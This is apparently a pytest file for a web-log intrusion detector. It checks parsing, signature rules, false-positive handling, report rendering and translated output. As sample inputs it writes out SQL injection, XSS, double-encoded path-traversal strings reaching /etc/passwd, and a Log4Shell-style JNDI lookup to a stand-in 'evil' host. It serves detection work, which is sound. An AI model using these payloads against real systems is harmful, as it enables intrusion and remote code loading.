import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from logsentinel.detectors import analyze, shannon_entropy
from logsentinel.parser import deep_decode, parse_line, parse_lines
from logsentinel.report import render_blocklist, render_html, render_json
from logsentinel.rules import match_rules
from logsentinel.samples import generate


def entry(target, ua="Mozilla/5.0", method="GET", status=200):
    line = f'1.2.3.4 - - [01/Dec/2026:09:00:00 +0000] "{method} {target} HTTP/1.1" {status} 10 "-" "{ua}"'
    return parse_line(line, 1)


def rule_ids(target, **kw):
    return {r.id for r, _ in match_rules(entry(target, **kw))}


def test_parse_line():
    e = entry("/a/b?x=1")
    assert (e.ip, e.method, e.path, e.status) == ("1.2.3.4", "GET", "/a/b", 200)
    assert parse_line("garbage") is None


def test_double_encoding_is_decoded():
    assert deep_decode("..%252f..%252fetc") == "../../etc"
    assert "LFI-002" in rule_ids("/d?file=..%252f..%252f..%252fetc%252fpasswd")


def test_signatures():
    assert "SQLI-001" in rule_ids("/p?id=1%20UNION%20ALL%20SELECT%201,2")
    assert "SQLI-002" in rule_ids("/p?id=1%27%20OR%20%271%27=%271")
    assert "XSS-001" in rule_ids("/s?q=%3Cscript%3Ealert(1)%3C/script%3E")
    assert "RCE-002" in rule_ids("/?x=${jndi:ldap://evil/a}")
    assert "SCAN-001" in rule_ids("/", ua="sqlmap/1.8")


def test_no_false_positive_on_benign_requests():
    for target in ["/", "/products?id=42", "/search?q=union+station+hotels",
                   "/blog/select-the-best-laptop", "/api/v1/items?page=3&sort=price",
                   "/docs/javascript-guide", "/static/app.js?v=1.2.3"]:
        assert rule_ids(target) == set(), target


def test_demo_log_detects_every_attacker_and_no_normal_user():
    res = analyze(parse_lines(generate()))
    cats = {ip: info["categories"] for ip, info in res.per_ip.items()}
    assert "sqli" in cats["203.0.113.10"]
    assert {"xss", "traversal"} <= cats["203.0.113.20"]
    assert {"rce", "ssrf"} <= cats["203.0.113.30"]
    assert "bruteforce" in cats["203.0.113.40"]
    assert any(a.rule_id == "BRUTE-002" for a in res.alerts)
    assert "scanner" in cats["203.0.113.50"]
    assert "flood" in cats["203.0.113.60"]
    flagged = {ip for ip, info in res.per_ip.items() if info["alerts"]}
    assert all(ip.startswith("203.0.113.") for ip in flagged), flagged
    assert res.per_ip["203.0.113.30"]["level"] in ("high", "critical")


def test_reports_render():
    res = analyze(parse_lines(generate()))
    assert "<table>" in render_html(res)
    assert '"alerts_total"' in render_json(res)
    assert "deny 203.0.113." in render_blocklist(res)


def test_html_report_escapes_attacker_payload():
    res = analyze([entry("/s?q=<script>alert(1)</script>")])
    assert "<script>alert(1)" not in render_html(res)


def test_entropy():
    assert shannon_entropy("aaaa") == 0
    assert shannon_entropy("abcd") == 2


def test_three_languages():
    from logsentinel import i18n
    from logsentinel.__main__ import main

    for key, values in i18n.MESSAGES.items():
        assert len(values) == 3 and all(values), key
    assert {r.id for r in __import__("logsentinel.rules", fromlist=["RULES"]).RULES} <= set(i18n.MESSAGES)
    titles = {"zh": "威胁分析报告", "ja": "脅威分析レポート", "en": "Threat Analysis Report"}
    try:
        for lang, title in titles.items():
            i18n.set_lang(lang)
            res = analyze(parse_lines(generate()))
            html_out = render_html(res)
            assert title in html_out and f'<html lang="{lang}">' in html_out
            brute = next(a for a in res.alerts if a.rule_id == "BRUTE-001")
            assert brute.name == i18n.MESSAGES["BRUTE-001"][i18n.LANGS.index(lang)]
        assert i18n.detect(["demo", "--lang", "ja"], "X_UNSET") == "ja"
        assert i18n.detect(["--lang=en"], "X_UNSET") == "en"
        assert main(["demo", "--lang", "en"]) == 2 and i18n.get_lang() == "en"
    finally:
        i18n.set_lang("zh")
